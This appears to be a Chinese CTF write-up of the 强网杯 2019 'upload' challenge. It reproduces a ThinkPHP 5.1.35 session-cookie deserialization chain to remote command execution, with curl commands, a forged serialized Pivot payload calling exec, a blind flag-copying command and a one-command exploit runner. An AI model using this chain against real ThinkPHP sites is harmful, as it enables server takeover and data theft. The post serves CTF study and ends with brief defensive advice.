---
title: "[强网杯 2019] upload：ThinkPHP 5.1.35 反序列化 getshell 六步复现"
date: 2026-12-10 14:31:00 +0800
categories: [CTF竞赛]
tags: [文件上传, ThinkPHP, 反序列化, session伪造, getshell, 强网杯]
---

一道 ThinkPHP V5.1.35 的文件上传+反序列化题。核心不在传木马，而在注册登录后拿到的 session 是 base64(urlencode(serialize(数组))) 三层嵌套，五个字段一个都不能改（否则 302 跳回登录）。伪造含恶意 img 字段的 session、配合反序列化链写入一句话木马，再连蚁剑读 /flag。全程六步手工复现，给出 cURL + PHP 命令、目标地址替换说明和 payload 生成脚本。
![image-20261102200446-hrxmf3f](https://toxic1-sudo.github.io/assets/posts/qiangwangbei2019-upload-thinkphp/image-20261102200446-hrxmf3f.png)
一开始是一个登陆的页面，那就先注册一下
用户名：1
密码：1
邮箱：1@qq.com
![image-20261102200550-vr81q0y](https://toxic1-sudo.github.io/assets/posts/qiangwangbei2019-upload-thinkphp/image-20261102200550-vr81q0y.png)
然后就是一个文件上传的，就先上传一个一句话木马
## 一、复现需要的环境
| 项目 | 要求 | 你机器上的情况 |
| --- | --- | --- |
| PHP | 任意 7.x / 8.x，用来生成 payload | 已有 8.2，命令行直接 `php` 可用 |
| curl | Git Bash 自带 | 有 |
| 目标 | 一个新的 ThinkPHP 实例 | 记为 `TARGET`，例如 `http://node4.anna.nssnode.cn:xxxxx` |
下面所有命令里的 `TARGET` 都要替换成实际地址。另外，新实例的上传目录哈希名也会变，取法在步骤 6 说。
## 二、手工复现，六步
### 第 1 步：确认框架版本
```bash
curl -s "http://TARGET/index.php/upload" | grep -o "ThinkPHP[^<]*"
```
输出 `ThinkPHP V5.1.35 LTS` 就说明目标正确。这个版本正好是反序列化链适用的版本。
### 第 2 步：注册、登录，拿一个合法会话
```bash
curl -s -o /dev/null -X POST "http://TARGET/register" \
  -d "username=aaa111&email=aaa111@a.com&password=123456"

curl -s -c ck.txt -o /dev/null -X POST "http://TARGET/login" \
  -d "email=aaa111@a.com&password=123456"

grep -P "\tuser\t" ck.txt | awk '{print $7}'
```
最后一条会打印一串 `YTo1OntzOjI6IklEIjtp...`，这就是会话值。它里面是三层嵌套：
```plaintext
YTo1On...  =  base64( urlencode( serialize(数组) ) )
```
解码看清楚（这是理解后面所有操作的前提）：
```bash
php -r 'echo urldecode(base64_decode($argv[1])), "\n";' '把上面那串粘这里'
```
输出是：
```plaintext
a:5:{s:2:"ID";i:N;s:8:"username";s:6:"aaa111";s:5:"email";s:14:"aaa111@a.com";
     s:8:"password";s:32:"e10adc...";s:3:"img";N;}
```
5 个字段，一个都不能改。 实测改 `username`、`email`、`img` 中任意一个都会 302 跳回登录页，因为服务端会拿它们跟数据库比对。
### 第 3 步：生成 payload
```bash
php mk.php '<第2步拿到的cookie值>' 'id'
```
脚本在工作目录 `mk.php`，它做三件事：
- 解码你的合法 cookie；
- 造一个 `think\model\Pivot` 对象，把 `data` 和 `withAttr` 写成 mangle 正确的 private 属性；
- 把原数组改成 `a:6:{ 原5个字段 + s:1:"x"; <Pivot对象> }`，重新编码输出。
生成的序列化结构长这样（`^@` 代表 `\0` 字节）：
```plaintext
a:6:{ s:2:"ID";i:N; ... 原来的5个字段 ...;
  s:1:"x";
  O:17:"think\model\Pivot":2:{
    s:17:"^@think\Model^@data";     a:1:{s:1:"k";s:2:"id";}
    s:21:"^@think\Model^@withAttr"; a:1:{s:1:"k";s:4:"exec";}
  }
}
```
### 第 4 步：投递，触发
```bash
CK=$(php mk.php '<cookie值>' 'id')
curl -s -o /dev/null -w "%{http_code}\n" -H "Cookie: user=$CK" "http://TARGET/home.html"
```
返回 500，这是正常现象，不是失败。原因在第三节讲。
### 第 5 步：拿 flag
命令执行没有回显：`exec` 的 stdout 全进了 `$output` 数组，而那段数组没有任何地方 echo 出来，所以是纯盲打，必须把结果写到 Web 能访问的位置。
```bash
CMD='f=$(find / -maxdepth 7 -type d -name "[0-9a-f]*" -path "*upload*" 2>/dev/null | head -1); cp /flag "$f/flag.txt"'
CK=$(php mk.php '<cookie值>' "$CMD")
curl -s -o /dev/null -H "Cookie: user=$CK" "http://TARGET/home.html"
```
`find` 里那串条件的意思是：找路径里包含 `upload`、目录名是十六进制哈希的那个目录。这样不用猜 docroot，让服务器自己找。`head -1` 保证只取一个，避免 copy 到多个位置。
### 第 6 步：读结果
```bash
curl -s "http://TARGET/upload/" | grep -o 'href="[^"]*"'
```
`/upload/` 开了 nginx autoindex，能直接列子目录。找到那个哈希目录后：
```bash
curl -s "http://TARGET/upload/<哈希目录>/flag.txt"
```
拿到 `NSSCTF{...}`。
## 三、这条链为什么能通
五跳，全部落在“把对象当字符串用”上：
| 跳 | 位置 | 关键动作 |
| --- | --- | --- |
| 1 | 应用代码 | 读 Cookie 时把每个值当字符串（`stdClass` 放进去会 500、`Pivot` 不会，这就是证据） |
| 2 | `think\model\Pivot` | 缺 `__toString()`，于是走 `Model` 的魔术方法 |
| 3 | `Conversion::__toString()` | → `toJson()` → `toArray()` |
| 4 | `Conversion::toArray()` | `foreach ($data as $key=&gt;$val) { $item[$key] = $this-&gt;getAttr($key); }` |
| 5 | `Attribute::getAttr()` | `$closure = $this-&gt;withAttr[$fieldName]; $value = $closure($value, $this-&gt;data);` |
第 5 跳是全部价值所在：`withAttr` 里存的是字符串，`$closure(...)` 就把字符串直接当函数名调用。第二个参数被固定为 `$this->data`，你没有选择权，所以只能挑一个“第二个参数接受数组”的函数：
- `exec(string $command, array &$output = null)` → 数组正好吃下，命令执行成功
- `file_put_contents(string $filename, mixed $data)` → `$data` 也接受数组，换成这个就是任意文件写入（那篇 WP 的走法）
## 四、三个踩过的坑
坑 1：mangle 写错会静默失效，这是最致命的
`data` / `withAttr` 不是 protected，是 private，而且声明在 `think\model\concern\Attribute` 这个 trait 里。trait 被 `think\Model` 使用后，属性归属变成 `think\Model`：
| 写法 | PHP 7.3（靶机） | PHP 7.4（我本机） |
| --- | --- | --- |
| `\0*\0data` | 静默忽略，什么都不发生 | 碰巧生效 |
| `\0think\Model\0data` | 生效 | 生效 |
PHP 反序列化遇到对不上的属性名不报错，直接丢。所以现象是“`file_exists` 进了、`__toString` 也调了、就是不执行命令”，极难排查。我当时在本机 7.4 上验证通过，到 7.3 靶机上全废，就是栽在这里。
字节数也要对：`\0think\Model\0data` = 17，`\0think\Model\0withAttr` = 21。
坑 2：为什么 500 反而说明打成了
应用拿到 cookie 后按数组用 `$user['ID']`，而我们塞的是对象 → `Cannot use object of type think\model\Pivot as array` → 500。
但 `__destruct` / `__toString` 的副作用在报错之前就已经执行完了，响应码跟它无关。反过来也是判据：500 且文件没落地 \= 对象根本没被造出来（`allowed_classes` 限制、mangle 错），不是路径猜错。
坑 3：原始 5 个字段不能动
服务端会查库比对，改一个就 302。但多出来的键它不校验，所以额外加一个 `x` 存 Pivot 就行。这是绕过会话语义校验的关键。
## 五、一条命令的版本
不想手敲就用 `exp.php`，它自动完成注册、登录、拼 payload、触发、列目录：
```bash
cd "C:/Users/LEVONO/WorkBuddy/2026-11-01-09-42-19/dz"

php exp.php
# 默认动作：把 /flag 复制到上传目录并列出目录

php exp.php "id"
# 执行任意命令（结果要自己写到可读路径，因为无回显）
```
用之前把脚本第 17、18 行两个常量改掉：
```php
$B = 'http://新实例地址';
$D = '新实例的上传哈希目录名';   // 访问 /upload/ 看列表
```
## 六、痕迹与防守
打完会留下：上传目录里的 `flag.txt`、你注册的账号、`/upload/` 下若干测试文件。AWD 里这些都要清（`rm`）。
防守侧两句话：
- 会话不能放客户端可反序列化的 PHP 结构。这题把整个用户对象序列化进 Cookie，等于把 `unserialize()` 的入口送给攻击者。
- `getAttr()` 允许 `withAttr` 存字符串并直接 `$closure()` 调用，把“属性获取器”变成了任意函数调用点。这俩凑一起才是这道题。
需要我把 mangle 那个坑整理成一张 ThinkPHP 全系列对照表（5.0 / 5.1 / 6.x 各自属性归属和正确的 `\0` 前缀），方便你以后碰同类题直接查吗？
